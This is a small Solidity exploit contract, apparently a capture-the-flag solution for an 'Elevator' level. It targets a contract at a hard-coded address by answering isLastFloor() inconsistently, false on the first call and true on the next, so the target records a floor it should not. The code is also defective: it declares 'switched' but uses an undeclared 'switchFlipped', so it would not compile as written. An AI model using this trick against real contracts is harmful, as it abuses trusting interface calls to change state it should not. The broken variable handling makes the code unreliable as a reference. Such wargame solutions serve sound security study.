// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./11_Elevator.sol";

contract Building {
    Elevator public el = Elevator(0xAc89A2083aAcBb2A48af8c7b475515Cd9F5db386);
    bool public switched = false;

    function hack() public {
        el.goTo(1);
    }

    function isLastFloor(uint) external returns (bool) {
        if (! switchFlipped) {
            switchFlipped = true;
            return false;
        } else {
            switchFlipped = false;
            return true;
        }
    }
}